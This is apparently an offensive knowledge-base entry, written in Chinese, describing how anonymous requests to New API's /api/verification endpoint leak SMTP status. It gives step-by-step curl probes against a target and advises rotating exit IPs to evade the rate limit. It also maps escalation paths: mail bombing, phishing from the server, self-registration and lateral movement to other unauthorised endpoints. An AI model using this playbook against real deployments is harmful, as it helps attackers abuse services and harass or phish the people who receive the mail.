# New API /api/verification 匿名 SMTP 状态泄露（info-expose）

## 1. 原理
New API 的 `/api/verification` 是「发送邮箱验证码」的公开接口（注册/找回密码都要用它）。该 handler 的鉴权装配为 0，但内部会先做邮箱格式校验、再调用 SMTP 发信模块；发信失败时把底层错误字符串**原样**塞进响应体的 `message` 返回给调用方。

于是：
- 邮箱格式非法 → 本地校验拦截，返回 `EMAIL_ADDRESS_REJECTED`（96B）
- 邮箱格式合法 → 进入发信模块 → SMTP 账户无效时返回 `invalid SMTP account`（50B）

对匿名攻击者而言，这等于一个免费的「服务端邮件子系统状态探针」：确认 SMTP 是否配置、是否可用、以及服务端确实走真实发信路径。更关键的是——**只要管理员把 SMTP 修好，同一个匿名端点立刻变成「任意邮箱无限发信」的触发器**（钓鱼信源 / 邮件轰炸 / 收件人存在性侧信道）。

## 2. 复现步骤（含判据）

前提：目标为 New API / one-api 系；本机需能出网（若本机直连被拒，走 HTTP 出口 `-x http://<ip>:<port>`；若本机有系统代理而想直连，加 `--noproxy '*'`）。

```bash
T=https://<TARGET>
PX=http://<出口IP>:<出口端口>      # 不需要代理时删掉所有 -x "$PX"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# ① 指纹（顺手确认是不是 New API）
curl -sS -k -x "$PX" -A "$UA" -D - -o /dev/null "$T/api/status" | grep -iE 'x-new-api-version|server'

# ② 基线：无 email → 本地校验拒绝（证明端点匿名存在）
curl -sS -k -x "$PX" -A "$UA" "$T/api/verification" -w '\n[%{http_code}|%{size_download}B]\n'
# 期望 200 / 96B  {"code":"EMAIL_ADDRESS_REJECTED","message":"Please enter a valid email address","success":false}

# ③ 核心：合法格式邮箱 → 进入发信路径，回显服务端 SMTP 状态
curl -sS -k -x "$PX" -A "$UA" "$T/api/verification?email=admin%40<目标域名>" -w '\n[%{http_code}|%{size_download}B]\n'
# 命中 200 / 50B  {"message":"invalid SMTP account","success":false}

# ④ 阴性对照 1：非法格式 → 仍是 EMAIL_ADDRESS_REJECTED（证明③不是随机兜底）
curl -sS -k -x "$PX" -A "$UA" "$T/api/verification?email=notanemail" -w '\n[%{http_code}|%{size_download}B]\n'

# ⑤ 阴性对照 2：换第三方域名邮箱 → 同文案（证明是服务端 SMTP 账户问题，与收件人无关）
#    注意：③⑤ 之间要间隔 ≥30s 或换出口，否则被限速
curl -sS -k -x "$PX" -A "$UA" "$T/api/verification?email=zzz9f2a%40gmail.com" -w '\n[%{http_code}|%{size_download}B]\n'
```

**判定三条同时成立才算数：**
1. 三条请求全程无 `Authorization`、无 `Cookie`，状态码 200（不是 401/403/404）；
2. 合法格式 vs 非法格式的响应体长度稳定二分：50B（`invalid SMTP account`）vs 96B（`EMAIL_ADDRESS_REJECTED`），重复 2 次一致；
3. 换成任意第三方域名邮箱仍返回 50B 同文案。

## 3. 限速（必须写进判据，否则会误判）
连续请求 `/api/verification` 会返回：

```
HTTP 429 | 76B | {"message":"发送过于频繁，请等待 23 秒后再试","success":false}
```

实测要点：
- 窗口约 30 秒，按**出口 IP** 计；
- 限速检查发生在**邮箱格式校验之前**——对 `email=notanemail` 这种非法输入也照样回 429，所以看到 429 说明「请求确实进了 handler」，但**不能**用来推断端点是否还记得你；
- 绕过方式：换出口 IP（出口池轮换）或老实等 30s。

## 4. 同族阴性对照（一次做完，省得反复投入）
| 请求 | 实测响应 | 结论 |
|---|---|---|
| `GET /api/reset_password?email=<真实邮箱>` | 200 / 29B `{"message":"","success":true}` | 无邮箱存在性 oracle |
| `GET /api/reset_password?email=<不存在邮箱>` | 200 / 29B 同上 | 无差分 |
| `GET /api/oauth/oidc?code=zz&state=aaaa…` | 403 / 68B `State parameter is empty or mismatched` | state 校验生效，伪造 state 推不动 |
| `GET /api/oauth/linuxdo?code=zz&state=aaaa…` | 403 / 68B 同上 | 同上 |
| `GET /api/oauth/telegram/login` | 410 / 143B `TELEGRAM_LEGACY_AUTH_REMOVED` | 旧 telegram 登录已下线 |

结论：**号池 / 第三方账号接管的链在恢复面是断的**，别在这几个端点上反复试。

## 5. 风险升级路径（怎么从 medium 往上走）
1. **SMTP 修好后**：`/api/verification` 变成匿名发信触发器 → 对任意邮箱无限发信（受 30s/IP 限速，可多出口放大），可做邮件轰炸、钓鱼信源、针对管理员邮箱的社工前置。
2. 该端点在正常配置下会发出带 **6 位十六进制验证码** 的邮件（见 KB「New API 邮箱验证注册绕过」条目：mail.tm 临时邮箱 + 本端点真实收码成功）→ 若同时 `register_enabled=true` 且无 turnstile，可自建账号进入 dashboard，再配合 `/api/models`、`/api/perf-metrics/*` 等未授权/半授权面横向。
3. 若 SMTP 报错文案进一步细化（如回显 host/user/端口），可直接升级为内部基础设施信息泄露。

## 6. 常见失败/误判
- **401/403**：该构建已给端点加鉴权 → 本条不成立，转向其它匿名面。
- **404 或返回 SPA 首页**：路由改名（部分分支为 `/api/user/verification`），换路径再试一次。
- **429**：只是限速，不是「端点变了」，等 30s 或换出口。
- **`success:true`**：SMTP 已修复 → 立刻按第 5 节第 1 条评估发信滥用面，这才是真正有危害的形态。
- **只测「无 email」一发就下结论**：会把它当成普通参数校验接口而漏掉，必须补合法格式邮箱这一发。

## 7. 关联
- KB#426：另一个 New API 定制构建的「全关闭」速判清单，把本端点当 SMTP 状态信号用（同一利用点、不同目标、polarity=negative），可作互补参考。
- KB「New API 邮箱验证注册绕过」：证明本端点在 SMTP 正常时真实发信。
- 同目标同产品的其它面：`/api/models` 漏挂 RootAuth、`/api/perf-metrics/*` 未授权、`/mj/image/:id` IDOR。